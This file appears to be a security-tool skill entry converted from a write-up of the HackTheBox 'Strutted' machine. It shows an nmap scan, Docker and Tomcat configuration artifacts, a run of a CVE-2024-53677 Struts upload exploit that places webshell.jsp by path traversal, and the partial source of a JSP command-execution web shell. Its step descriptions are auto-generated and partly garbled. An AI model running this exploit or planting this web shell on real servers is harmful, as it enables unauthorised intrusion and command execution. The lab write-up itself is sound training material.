---
id: challenge-nmap-ffdb1c
name: Nmap (fc0cc3)
description: For the foothold, there is no way to directly use the exploit script to get the hot verse shell, and there are also rabbit holes for upload and upload, which is somewhat confusing. For user and root, it is very simple and clear to exploit. Why do we need to upload the location to ../../shell.jsp instead of ../shell.jsp. The main reason we can find from web.xml
category: misc
triggers: [nmap, encoding, ctf 11]
tools: [nmap, burpsuite, wget, python, strings, file, tcpdump, git, docker]
artifacts: [.xml, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-b7d9b43f07d8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-b7d9b43f07d8.json` (`TECH-BEB4DE4206D5F23F`)
**Source validation:** `imported`

## When to use

- Nmap
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.95 scan initiated Thu Jul 24 14:22:20 2025 as: /usr/lib/nmap/nmap --privileged -sC -sV -Pn -oN ./nmap.txt {target_ip}
Nmap scan report for {target_ip}
Host is up (0.43s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://strutted.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Jul 24 14:33:15 2025 -- 1 IP address (1 host up) scanned in 655.08 seconds
```

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Strutted] └─$ cat tomcat-users.xml

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: UTF-8 17 17 {target_ip} 9.4.46.v20220331 true 2.14.1 2.14.1

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Strutted] └─$ cat Dockerfile FROM --platform=linux/amd64 openjdk:17-jdk-alpine #FROM openjdk:17-jdk-alpine RUN apk add --no-cache maven COPY strutted /tmp/strutted WORKDIR /tmp/strutted RUN mvn clean package FROM tomcat:9.0 RUN rm -rf /usr/local/tomcat/webapps/ RUN mv /usr/local/tomcat/webapps.dist/ /usr/local/tomcat/webapps/ RUN rm -rf /usr/local/tomcat/webapps/ROOT COPY --from=0 /tmp/strutted/target/strutted-1.0.0.war /usr/local/tomcat/webapps/ROOT.war COPY ./tomcat-users.xml /usr/local/tomcat/conf/tomcat-users.xml COPY ./context.xml /usr/local/tomcat/webapps/manager/META-INF/context.xml EXPOSE 8080 CMD ["catalina.sh", "run"]

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Strutted/CVE-2024-53677-S2-067] └─$ python3 S2-067.py -u http://strutted.htb --upload_endpoint upload.action --files webshell.jsp --destination ../../webshell.jsp [INFO] Uploading files to http://strutted.htb/upload.action... [SUCCESS] File webshell.jsp uploaded successfully: ../../webshell.jsp [INFO] Verifying uploaded file: http://strutted.htb/webshell.jsp [INFO] File not accessible. HTTP Status: 404

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: <% String action = request.getParameter("action"); String output = ""; try { if ("cmd".equals(action)) { // Execute system commands String cmd = request.getParameter("cmd"); if (cmd != null) { Process p = Runtime.getRuntime().exec(cmd); BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream())); String line; while ((line = reader.readLine()) != null) { output += line + "\n"; } reader.close(); } } else if ("upload".equals(action)) { // File upload String filePath = request.getParameter("path"); String fileContent = request.getParameter("content"); if (filePath != null && fileContent != null) { File file = new File(filePath); try (BufferedWriter writer = new BufferedWriter(new FileWriter(file))) { writer.write(fileContent); } output = "File uploaded to: " + filePath; } el

## Placeholders to review

`PORT`, `STATE`, `SERVICE`, `VERSION`, `ED25519`, `CPE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
